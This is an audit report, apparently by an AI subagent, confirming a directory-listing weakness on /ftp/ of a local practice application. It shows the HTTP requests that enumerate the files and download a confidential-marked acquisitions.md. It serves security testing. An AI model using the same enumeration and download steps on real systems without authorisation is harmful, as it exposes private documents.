# H1 Audit — directoryListingChallenge on /ftp/

**Hypothesis**: Directory listing on /ftp/ exposes confidential documents that can be downloaded (e.g. acquisitions.md).  
**Auditor**: independent subagent (no verifier evidence consulted)  
**Target**: http://localhost:3000  
**Date**: 2026-08-02  

## Method

Independent reproduction via raw HTTP only:

1. `GET http://localhost:3000/ftp/` — check whether directory listing is enabled.
2. Parse listed filenames from the HTML response.
3. `GET http://localhost:3000/ftp/acquisitions.md` — attempt download of a confidential-looking document named in the listing (chosen as the concrete example from the hypothesis statement).

Success criterion: (a) listing response is 200 with an HTML directory index containing multiple file names; (b) at least one confidential document is downloadable with 200 and non-empty body content that is clearly sensitive/internal.

## Observations

### Request 1 — directory listing

```
GET /ftp/ HTTP/1.1
Host: localhost:3000
```

**Response**:
- Status: `200 OK`
- `Content-Type: text/html; charset=utf-8`
- HTML title: `listing directory /ftp/`
- Body is a standard serve-static style directory index (`ul#files` etc.)

**Filenames extracted from listing links** (independent parse of response HTML):

- `quarantine` (subdir)
- `acquisitions.md`
- `announcement_encrypted.md`
- `coupons_2013.md.bak`
- `eastere.gg`
- `encrypt.pyc`
- `incident-support.kdbx`
- `legal.md`
- `package-lock.json.bak`
- `package.json.bak`
- `suspicious_errors.yml`

Directory listing is enabled and unauthenticated.

### Request 2 — download confidential document

```
GET /ftp/acquisitions.md HTTP/1.1
Host: localhost:3000
```

**Response**:
- Status: `200 OK`
- `Content-Type: text/markdown; charset=UTF-8`
- `Content-Length: 909`
- Body begins with:

```markdown
# Planned Acquisitions

> This document is confidential! Do not distribute!

Our company plans to acquire several competitors within the next year.
This will have a significant stock market impact as we will elaborate in
detail in the following paragraph:
...
Our shareholders will be excited. It's true. No fake news.
```

Document content explicitly labels itself confidential and discusses planned competitor acquisitions / stock market impact — i.e. sensitive internal material exposed via public URL.

### Spot checks on other listed paths

| Path | HTTP status | Note |
|------|-------------|------|
| `/ftp/legal.md` | 200 | Also downloadable |
| `/ftp/package.json.bak` | 403 | Blocked by extension filter (still listed) |
| `/ftp/eastere.gg` | 403 | Blocked by extension filter (still listed) |
| `/ftp/coupons_2013.md.bak` | 403 | Blocked by extension filter (still listed) |

Even where some extensions return 403, the listing itself exposes names, and markdown confidential docs download freely.

## Verdict

**audited-confirmed**

Independent reproduction succeeds: unauthenticated directory listing on `/ftp/` enumerates files including confidential material, and `acquisitions.md` is directly downloadable with confidential body content. Matches class `directoryListingChallenge`.
